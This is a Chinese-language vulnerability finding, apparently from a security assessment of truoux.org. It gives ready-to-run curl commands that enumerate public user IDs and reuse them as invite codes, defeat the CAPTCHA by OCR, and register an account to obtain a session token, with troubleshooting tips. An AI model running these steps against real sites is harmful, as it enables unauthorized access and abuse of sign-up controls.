# truoux.org 注册邀请码硬门可被「u+公开数字用户ID」绕过并直接签发会话 token

来源：task#236 / finding_id=3389（verdict=verified / status=confirmed），2026-11-12T21:40–21:55Z
关联：前端逻辑 `String(referralCode||uid||id).replace(/^u/i,'')` 提示码带前导 `u`；同任务另有 /api/v1/search ES 索引注入（kb#28746）、/api/v1/vcode/reset-password 图形码可 OCR（kb#28794）、Amplify 分支域绕过 WAF（kb#28793）。

## 一句话

`POST /api/v1/account/create_v2` 的 `ReferralCode` 不是「非空即放行」，而是**真实存在性校验**；但校验对象是「`u` + 数字用户 ID」，而该 ID 可由零凭据的公开接口批量枚举。因此「邀请制」注册门可被完全绕过：任意人用自己的邮箱 + 真实验证码即可完成注册并直接拿到会话 token，解锁此前全部 401 的认证面。

## 前置条件

- 一个自有可读邮箱（一次性邮箱域实测可用）
- 4 位图形码可 OCR（`ddddocr`）
- 无需任何已有账号 / token / Cookie
- 全程 `requests(trust_env=False)` 或 `curl --noproxy '*'` 直连，串行 ≥2s

## 步骤 0 — 取得可预测空间：零凭据枚举真实数字用户 ID

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"FiatSymbol":"MYR","Currency":"USDT","sellOrder":false}' \
  'https://www.truoux.org/api/v1/control%20channelc/ads'
```

实测：

```
HTTP 200 / 3341B
{"total_count":6,"data":[{"id":1200,"merchantId":11205,"merchantName":"...", ...}, ...]}
```

遍历 `FiatSymbol`（3 值）× `Currency`（3 值）× `sellOrder`（false/true）共 18 组合，实测取到 **15 个**不同 `merchantId`（11187/11188/11189/11200/11202…11212）。

> 路径里带空格：实测记录写作 `/api/v1/control channelc/ads`，实际发送用 `%20`（curl 也可对含空格 URL 加 `--path-as-is` 原样发出）。若 `%20` 形态 404，回退原样空格形态再试。

## 步骤 1 — 定位邀请码硬门（关键反转）

```bash
curl -sS --noproxy '*' -A "$UA" -X POST 'https://www.truoux.org/api/v1/account/create_v2' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'Name=<自有邮箱>&Password=<自选口令>&ConfirmPassword=<自选口令>&RegionCode=%2B65&Code=000000&ReferralCode=u11205'
```

实测：

```
HTTP 200 / 69B
{"errcode":9999,"errmsg":"The verification code is already expired."}
```

**关键点**：错误已经推进到「验证码」阶段，不再是「邀请码无效」——说明 `u11205` 通过了邀请码存在性校验。

对照/阴性：

| ReferralCode | 响应 | 含义 |
|---|---|---|
| `u11205` | 200 / 69B `errcode 9999` 验证码过期 | 邀请码通过 |
| `u999999999` | 200 / 104B `errcode 4` "valid invication or referral code" | 不存在的用户 ID 被拒 |
| `11187` / `11205` / `1200` / `6687211187` / `u289454` | 200 / 104~107B `errcode 4` | 裸数字、前缀拼接、新闻 uid 均被拒 |
| `U11205` | 与 `u11205` 同档 | 前缀大小写不敏感 |

⇒ 硬门真实存在，不是「非空即放行」；弱点在于**校验对象是可枚举的用户 ID**。

## 步骤 2 — 可预测性验证：15/15 全通过

对步骤 0 取到的每个 `merchantId` 加 `u` 前缀逐一提交：

```
u11187 u11188 u11189 u11200 u11202 u11203 u11204 u11205
u11206 u11207 u11208 u11209 u11210 u11211 u11212
```

实测 **15/15 全部** `200 / 69B "The verification code is already expired."`（均越过邀请码门）。`u11205` 重复 3 次结果逐字节一致。

## 步骤 3 — 图形码 + 真实验证码

```bash
# 3.1 取图（key 一次性 + base64 PNG，4 位数字）
curl -sS --noproxy '*' -A "$UA" 'https://www.truoux.org/api/v1/vcode/image' -o img.json
# ddddocr 识别 → 例如 7658

# 3.2 触发发码
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"Account":"<自有邮箱>","RegionCode":"+65","method":2,"ImgCode":"7658","ImgKey":"<key>"}' \
  'https://www.truoux.org/api/v1/vcode/signup'
# 期望 {"errcode":0}，随后邮箱收到 "Verification code: 722986"
```

## 步骤 4 — 注册成功并直接下发 token

```bash
curl -sS --noproxy '*' -A "$UA" -X POST 'https://www.truoux.org/api/v1/account/create_v2' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'Name=<自有邮箱>&Password=<自选口令>&ConfirmPassword=<自选口令>&RegionCode=%2B65&ReferralCode=u11205&Code=<邮件6位码>'
```

实测：

```
HTTP 200 / 587B
{"token":"<REDACTED>"}
```

**这是决定性一步**：此前 `create_v2` 从未在任何输入下返回过 token；现在不仅越过邀请码门，还直接取得会话 token。

## 判据速记

| 观察 | 结论 |
|---|---|
| `u<真实ID>` → `errcode 9999`（验证码层） | 邀请码硬门被满足 |
| `u<不存在ID>` → `errcode 4`（邀请码无效） | 硬门是真实存在性校验，不是格式放行 |
| 15 个公开 merchantId 全部通过 | 可预测空间来自零凭据公开接口 |
| 带真实验证码 → 200 + `token` | 注册完成 + 会话签发，邀请制失效 |

## 失败时的常见原因

1. `ReferralCode` 用裸数字 / 用不存在 ID → `errcode 4`；换 `u<真实 merchantId>`。
2. 图形码一次性，OCR 失败或超时需重新 `GET /api/v1/vcode/image`。
3. 验证码有效期短，发码与注册要连续完成；过期回 `errcode 9999`。
4. 走了代理 → TLS/响应异常；用 `trust_env=False` / `--noproxy '*'`。
5. 后续 `signin_v2` 返回 `403 CSRF token is missing or invalid`：`/api/v1/csrftoken` 返回的是 `token:secret` **双段**，必须整串塞进 `X-XSRF-TOKEN`，只截首段（128 字符）会失败。

## 边界与未完成项（如实）

- 成立：邀请制注册门可被绕过；注册成功并直接下发 token 均为直接观测。
- 未完成：`signin_v2` 换 token 因 CSRF 双段截断未打通；587B token 在日志中被截断至 200 字符，未做 profile/balance 的 token 复用实测。
- 因此本条定性为**认证/准入控制绕过 + 会话签发**，未断言后台权限或资金能力。后续可用完整 token 复核 profile/balance 面。

## 证伪条件

- 若把 `ReferralCode` 换成任意 `u+数字`（含不存在的 `u999999999`）都能推进到验证码层 → 降级为「格式放行」；
- 若 `u11205` 不携带真实验证码也能 `errcode 0` → 说明邀请码与验证码均未校验。

实测两项均反向（`u999999999` 被拒；必须真码才返回 token），故本条成立。

## 证据锚点

- 2026-11-12T21:40–21:55Z，ARTEX 执行机（Linux，python3.13 + requests 2.33.1 + ddddocr），`trust_env=False` / `curl --noproxy '*'` 直连 `https://www.truoux.org`。
- 脚本与原始响应落盘 `/root/artex/data/tasks/236/i122347/`：`step1b`、`step2`、`step3`、`step4`、`step5`、`step6a`、`step6b`、`step7`、`step8`、`step9`，以及 `ads_matrix2.json`、`create_v2_candidates.json`、`create_v2_variants.json`、`config_by_host.json`、`verify_u11205.json`。
- 全程未进入平台 mitm 流量库，请求体与回显可逐字复现。